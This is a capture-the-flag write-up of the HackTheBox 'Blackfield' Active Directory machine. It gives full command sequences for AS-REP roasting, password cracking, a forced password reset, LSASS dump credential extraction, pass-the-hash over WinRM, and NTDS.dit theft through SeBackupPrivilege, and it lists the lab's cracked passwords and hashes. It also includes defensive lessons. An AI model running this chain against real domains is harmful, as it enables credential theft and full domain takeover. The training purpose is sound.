# 🏴 Blackfield — HackTheBox Writeup

> **Platform:** HackTheBox
> **Difficulty:** Hard
> **OS:** Windows Server — Active Directory Domain Controller
> **Author:** [Tanvir Ahmed](https://github.com/Tanvir-2) | [Portfolio](https://tanvirkarim.it)
> **Status:** ✅ Completed
> **Tags:** `Active Directory` `SMB` `AS-REP Roasting` `ForceChangePassword` `BloodHound` `LSASS Dump` `mimikatz` `Pass-the-Hash` `SeBackupPrivilege` `NTDS.dit` `Domain Compromise`

---

## 📋 Table of Contents

1. [Lab Overview](#lab-overview)
2. [Reconnaissance](#reconnaissance)
3. [SMB Enumeration — Building a User List](#smb-enumeration--building-a-user-list)
4. [AS-REP Roasting](#as-rep-roasting)
5. [RPC Enumeration & BloodHound](#rpc-enumeration--bloodhound)
6. [ForceChangePassword — Taking Over audit2020](#forcechangepassword--taking-over-audit2020)
7. [LSASS Dump → svc_backup](#lsass-dump--svc_backup)
8. [Initial Access — Pass-the-Hash](#initial-access--pass-the-hash)
9. [Privilege Escalation — SeBackupPrivilege → NTDS.dit](#privilege-escalation--sebackupprivilege--ntdsdit)
10. [Domain Admin](#domain-admin)
11. [Flags](#flags)
12. [Attack Chain](#-attack-chain)
13. [Skills Demonstrated](#-skills-demonstrated)
14. [Lessons Learned](#-lessons-learned)
15. [References](#references)
16. [Tools Used](#tools-used)

---

## 🏛️ Lab Overview

| Field | Details |
|-------|---------|
| **Target IP** | `10.129.229.17` |
| **Domain** | `blackfield.local` |
| **OS** | Windows Server — Active Directory Domain Controller |
| **Difficulty** | Hard |
| **Focus Areas** | SMB enumeration, AS-REP Roasting, ACL abuse, LSASS credential extraction, SeBackupPrivilege |

**Lab Summary:**
Blackfield is a hard-rated Active Directory box chaining five distinct techniques into a full domain compromise. An anonymously-readable SMB share leaks the domain user list, which feeds an **AS-REP Roast** that cracks the `support` account. BloodHound reveals `support` can force-change `audit2020`'s password; that account can read a **forensic share** containing an **LSASS memory dump**. Extracting the dump yields `svc_backup`'s NT hash (pass-the-hash for the user flag), and `svc_backup`'s membership in **Backup Operators** (`SeBackupPrivilege`) allows exfiltrating `NTDS.dit` to recover the Administrator hash.

---

## 🔍 Reconnaissance

### Port Scan

```bash
nmap -sC -sV -sS -A -T5 -p- -Pn 10.129.229.17
```

![Nmap Scan Results](screenshots/01_nmap_scan.png)

The scan identifies a **Domain Controller** for `blackfield.local` — DNS, Kerberos, SMB, LDAP, and WinRM are exposed. Add the domain to `/etc/hosts`:

```bash
echo "10.129.229.17 blackfield.local" | sudo tee -a /etc/hosts
```

---

## 📂 SMB Enumeration — Building a User List

### List Shares

```bash
smbclient -L 10.129.229.17
```

![SMB Share Listing](screenshots/02_smbclient_list.png)

A non-default share, **`profiles$`**, is readable anonymously:

```bash
smbclient //10.129.229.17/profiles$
```

![profiles$ Share](screenshots/03_profiles_share.png)

> **🎯 Key Finding:** The `profiles$` share contains one directory per domain user. Listing it yields a complete **username list** — the raw material for Kerberos attacks. Save the names to `blackuser.txt`.

---

## 🎟️ AS-REP Roasting

Accounts with Kerberos pre-authentication disabled will return an AS-REP encrypted with the user's key to *any* unauthenticated requester — a crackable hash. The user list was tested with Impacket's `GetNPUsers`:

```bash
impacket-GetNPUsers -dc-ip 10.129.229.17 blackfield.local/ -usersfile blackuser.txt > result.txt
grep -v 'Client not found in kerberos database' result.txt
```

![GetNPUsers AS-REP](screenshots/04_getnpusers.png)

The **`support`** account has no pre-authentication set, yielding a `$krb5asrep$` hash. Crack it offline with John:

```bash
john hash.txt --wordlist=/usr/share/wordlists/rockyou.txt
```

![John Crack](screenshots/05_john_crack.png)

```
support : #00^BlackKnight
```

---

## 🔗 RPC Enumeration & BloodHound

### Validate over RPC

```bash
rpcclient -U support%#00^BlackKnight 10.129.229.17
```

![rpcclient Enumeration](screenshots/06_rpcclient.png)

### Map the Domain with BloodHound

```bash
bloodhound-python -u support -p '#00^BlackKnight' -d blackfield.local -ns 10.129.229.17 -c all
```

![BloodHound Collection](screenshots/07_bloodhound.png)

Reviewing `support`'s **First Degree Object Control** in BloodHound reveals a powerful ACL: `support` holds **ForceChangePassword** over the **`audit2020`** account.

![BloodHound ForceChangePassword](screenshots/08_forcechangepassword.png)

> **🎯 Finding:** `support` can reset `audit2020`'s password without knowing the current one — a direct account takeover primitive exposed by a misconfigured ACL.

---

## 🔑 ForceChangePassword — Taking Over audit2020

Using `support`'s ForceChangePassword right, reset `audit2020`'s password via `rpcclient`:

```bash
rpcclient -U support%#00^BlackKnight 10.129.229.17
rpcclient $> setuserinfo2 audit2020 23 'Password@1'
```

![setuserinfo2 audit2020](screenshots/09_setuserinfo2.png)

> **🎯 Finding:** `setuserinfo2 ... 23` sets a new NT password hash for the target. The attacker now controls `audit2020` with a known password.

---

## 🧠 LSASS Dump → svc_backup

With `audit2020`'s new credentials, a previously inaccessible **`forensic`** share becomes readable:

```bash
smbclient -U 'audit2020' //10.129.229.17/forensic
```

![forensic Share](screenshots/10_forensic_share.png)

Inside `memory_analysis` sits **`lsass.zip`** — a compressed LSASS process memory dump. Download and extract it:

```bash
# from the smbclient session
smb: \memory_analysis\> get lsass.zip

# locally
unzip lsass.zip      # -> lsass.DMP
```

![lsass.zip Download](screenshots/11_lsass_download.png)

### Extract Credentials from the Dump

LSASS memory holds cached NT hashes and Kerberos material. Parse the dump with mimikatz (or `pypykatz` on Linux):

```
mimikatz # sekurlsa::minidump lsass.DMP
mimikatz # sekurlsa::logonpasswords
```

```bash
# Linux alternative
pypykatz lsa minidump lsass.DMP
```

![mimikatz LSASS Extraction](screenshots/12_mimikatz.png)

The dump yields the NT hash for **`svc_backup`**:

```
svc_backup : 9658d1d1dcd9250115e2205d9f48400d
```

---

## 🚪 Initial Access — Pass-the-Hash

No cracking needed — replay the NT hash directly over WinRM:

```bash
evil-winrm -i 10.129.229.17 -u svc_backup -H 9658d1d1dcd9250115e2205d9f48400d
```

![Evil-WinRM Pass-the-Hash](screenshots/13_evilwinrm_svcbackup.png)

### User Flag

```powershell
C:\Users\svc_backup\Desktop> type user.txt
```

![User Flag](screenshots/14_user_flag.png)

```
user.txt: <paste value from your screenshot>
```

> **Note:** the flag value is in your screenshots rather than the exported text — drop the exact string in here before publishing.

---

## 🔺 Privilege Escalation — SeBackupPrivilege → NTDS.dit

Enumerating `svc_backup` shows membership in the **Backup Operators** group, which grants **`SeBackupPrivilege`** — the right to read *any* file on the system, bypassing ACLs. The goal: exfiltrate the AD database (`NTDS.dit`) and the SYSTEM hive, then dump every domain hash offline.

```powershell
whoami /priv    # SeBackupPrivilege: Enabled
```

![SeBackupPrivilege](screenshots/15_sebackupprivilege.png)

### Step 1 — Shadow-copy the system drive

`NTDS.dit` is locked while the DC runs, so create a shadow copy with `diskshadow`. Author a script (`raj.dsh`):

```
set context persistent nowriters
add volume c: alias raj
create
expose %raj% z:
```

Run it on the target:

```powershell
diskshadow /s raj.dsh
```

![diskshadow Shadow Copy](screenshots/16_diskshadow.png)

### Step 2 — Copy NTDS.dit from the shadow copy

Use `robocopy` with backup mode (`/b`), which leverages SeBackupPrivilege to read the locked file:

```powershell
robocopy /b z:\windows\ntds . ntds.dit
```

![robocopy NTDS.dit](screenshots/17_robocopy_ntds.png)

### Step 3 — Save the SYSTEM registry hive

The SYSTEM hive holds the boot key needed to decrypt `NTDS.dit`:

```powershell
reg save hklm\system C:\tmp\system
```

![reg save SYSTEM](screenshots/18_reg_save.png)

### Step 4 — Exfiltrate both files

```powershell
# from the evil-winrm session
download ntds.dit
download system
```

![Download NTDS and SYSTEM](screenshots/19_download.png)

---

## 👑 Domain Admin

With `ntds.dit` and the SYSTEM hive local, dump every domain hash offline with `secretsdump`:

```bash
impacket-secretsdump -ntds ntds.dit -system system LOCAL
```

![secretsdump Hash Dump](screenshots/20_secretsdump.png)

The Administrator NT hash is recovered:

```
administrator : 184fb5e5178480be64824d4cd53b99ee
```

Replay it over WinRM for a Domain Admin shell (pass-the-hash):

```bash
evil-winrm -i 10.129.229.17 -u administrator -H 184fb5e5178480be64824d4cd53b99ee
```

![Evil-WinRM as Administrator](screenshots/21_evilwinrm_admin.png)

> **🏆 Full domain compromise** — Administrator on the Domain Controller.

---

## 🚩 Flags

```powershell
C:\Users\Administrator\Desktop> type root.txt
```

![Root Flag](screenshots/22_root_flag.png)

| Flag | Location | Value |
|------|----------|-------|
| **user.txt** | `C:\Users\svc_backup\Desktop\user.txt` | *(paste from your screenshot)* |
| **root.txt** | `C:\Users\Administrator\Desktop\root.txt` | *(paste from your screenshot)* |

> **Note:** both flag values are in your screenshots rather than the exported text — fill them in from your own captures before publishing.

---

## 🗺️ Attack Chain

```
┌─────────────────────────────────────────────────────────────────────────┐
│                      BLACKFIELD — ATTACK CHAIN                         │
└─────────────────────────────────────────────────────────────────────────┘

[Attacker 10.10.x.x]
        │
        │ 1. Nmap → DC for blackfield.local (DNS, Kerberos, SMB, LDAP, WinRM)
        ▼
[SMB Enumeration]
        │
        │ 2. smbclient -L → profiles$ readable anonymously
        │ 3. profiles$ = one dir per user → build blackuser.txt
        ▼
[AS-REP Roasting]
        │
        │ 4. impacket-GetNPUsers -usersfile blackuser.txt
        │        → support has no pre-auth → $krb5asrep$ hash
        │ 5. john --wordlist=rockyou.txt → support : #00^BlackKnight
        ▼
[ACL Abuse — BloodHound]
        │
        │ 6. bloodhound-python → support has ForceChangePassword on audit2020  ⭐
        │ 7. rpcclient setuserinfo2 audit2020 23 'Password@1'
        ▼
[Forensic Share → LSASS]
        │
        │ 8. smbclient -U audit2020 //.../forensic → memory_analysis\lsass.zip
        │ 9. unzip → lsass.DMP ; mimikatz / pypykatz
        │        → svc_backup : 9658d1d1dcd9250115e2205d9f48400d
        ▼
[Initial Access — svc_backup (Pass-the-Hash)]
        │
        │ 10. evil-winrm -u svc_backup -H 9658...400d → user.txt
        │ 11. whoami /priv → SeBackupPrivilege (Backup Operators)  ⭐
        ▼
[Privesc — SeBackupPrivilege → NTDS.dit]
        │
        │ 12. diskshadow /s raj.dsh → shadow copy C: as Z:
        │ 13. robocopy /b z:\windows\ntds . ntds.dit
        │ 14. reg save hklm\system C:\tmp\system
        │ 15. download ntds.dit + system
        ▼
[Domain Admin]
        │
        │ 16. impacket-secretsdump -ntds ntds.dit -system system LOCAL
        │        → administrator : 184fb5e5178480be64824d4cd53b99ee
        │ 17. evil-winrm -u administrator -H 184f...99ee → root.txt
        ▼
[🏆 DOMAIN PWNED]
```

---

## 🛡️ Skills Demonstrated

| # | Skill | MITRE ATT&CK Technique | TTP ID |
|---|-------|------------------------|--------|
| 1 | Port scanning & DC identification | Network Service Discovery | T1046 |
| 2 | Anonymous SMB share enumeration | Network Share Discovery | T1135 |
| 3 | Username harvesting from a share | Account Discovery: Domain Account | T1087.002 |
| 4 | AS-REP Roasting | Steal or Forge Kerberos Tickets: AS-REP Roasting | T1558.004 |
| 5 | Offline hash cracking (John) | Brute Force: Password Cracking | T1110.002 |
| 6 | AD ACL mapping (BloodHound) | Permission Groups Discovery: Domain Groups | T1069.002 |
| 7 | ForceChangePassword ACL abuse | Account Manipulation | T1098 |
| 8 | LSASS memory credential extraction | OS Credential Dumping: LSASS Memory | T1003.001 |
| 9 | Pass-the-Hash over WinRM | Use Alternate Auth Material: Pass-the-Hash | T1550.002 |
| 10 | SeBackupPrivilege abuse | Abuse Elevation Control / File System Permissions | T1548 |
| 11 | NTDS.dit exfiltration via shadow copy | OS Credential Dumping: NTDS | T1003.003 |
| 12 | Offline hash extraction (secretsdump) | OS Credential Dumping | T1003 |

---

## 📚 Lessons Learned

### 🔴 Offensive Perspective

1. **Anonymous shares build your target list.** The `profiles$` share handed over every username on the domain. Always enumerate SMB with and without credentials — a readable share is often the first domino.

2. **AS-REP Roast the whole user list early.** Any account with pre-auth disabled leaks a crackable hash to an unauthenticated attacker. `GetNPUsers` across a discovered user list is a zero-cost check that frequently pays off — here it cracked `support`.

3. **BloodHound finds the non-obvious path.** `support` had no interesting shell access, but held `ForceChangePassword` over `audit2020`. ACL edges like ForceChangePassword, GenericAll, and WriteDACL are the real AD attack surface — always collect and review them.

4. **Forensic artifacts are credential stores.** An LSASS dump left on a share is equivalent to handing over live credentials. Always inspect "forensic," "backup," and "memory" shares — they hold exactly what an attacker wants.

5. **SeBackupPrivilege = read anything = Domain Admin.** Backup Operators can bypass file ACLs, shadow-copy the system drive, and exfiltrate `NTDS.dit`. It's one of the most reliable AD escalations — enumerate `whoami /priv` on every account.

### 🔵 Defensive Perspective

1. **Lock down anonymous SMB.** The `profiles$` share should never be anonymously readable. Restrict share and NTLM access, and disable null sessions so the user list cannot be harvested.

2. **Require Kerberos pre-authentication everywhere.** Audit for `DONT_REQ_PREAUTH` and remove it; it is almost never needed and directly enables AS-REP Roasting.

3. **Audit and minimize ACLs.** ForceChangePassword and similar rights between non-admin accounts are dangerous. Review BloodHound-style ACL paths regularly and remove unnecessary delegations.

4. **Never store LSASS dumps on reachable shares.** Memory dumps contain plaintext-equivalent credentials. Keep forensic artifacts encrypted, access-controlled, and off general file shares.

5. **Treat Backup Operators as Tier-0.** Minimize membership, monitor for `diskshadow`/`robocopy /b` of `ntds.dit`, and alert on shadow-copy creation on domain controllers.

### 🟡 Key Takeaways

- **Chained misconfigurations, not a single exploit** — Blackfield stacked anonymous SMB, AS-REP Roasting, ACL abuse, an exposed LSASS dump, and SeBackupPrivilege.
- **Hashes are credentials** — Pass-the-Hash moved from `svc_backup` to Administrator with no password ever cracked at those steps.
- **Privileged groups are escalation primitives** — both DnsAdmins (elsewhere) and Backup Operators turn a limited account into full domain control.
- **Enumeration is the whole game** — every pivot came from reading something that should not have been readable.

---

## 📎 References

| Resource | URL |
|----------|-----|
| SeBackupPrivilege escalation (ired.team) | https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges |
| Impacket | https://github.com/fortra/impacket |
| BloodHound | https://github.com/SpecterOps/BloodHound |
| pypykatz | https://github.com/skelsec/pypykatz |
| Evil-WinRM | https://github.com/Hackplayers/evil-winrm |
| MITRE ATT&CK — AS-REP Roasting | https://attack.mitre.org/techniques/T1558/004/ |
| MITRE ATT&CK — LSASS Memory | https://attack.mitre.org/techniques/T1003/001/ |
| MITRE ATT&CK — NTDS | https://attack.mitre.org/techniques/T1003/003/ |
| HackTheBox — Blackfield | https://www.hackthebox.com/ |

---

## 🧰 Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning and DC identification |
| `smbclient` | Share enumeration and username harvesting |
| `impacket-GetNPUsers` | AS-REP Roasting |
| `john` | Offline AS-REP hash cracking |
| `rpcclient` | RPC enumeration and ForceChangePassword (`setuserinfo2`) |
| `bloodhound-python` | AD ACL / attack-path mapping |
| `mimikatz` / `pypykatz` | LSASS dump credential extraction |
| `evil-winrm` | Pass-the-Hash WinRM shells |
| `diskshadow` / `robocopy` | Shadow copy and NTDS.dit exfiltration |
| `impacket-secretsdump` | Offline NTDS.dit hash dumping |

---

<div align="center">

**[⬅ Back to Portfolio](https://github.com/Tanvir-2) | [🌐 tanvirkarim.it](https://tanvirkarim.it)**

*Blackfield — HackTheBox | Hard | AD: AS-REP Roast → ForceChangePassword → LSASS → SeBackupPrivilege → NTDS.dit*

</div>
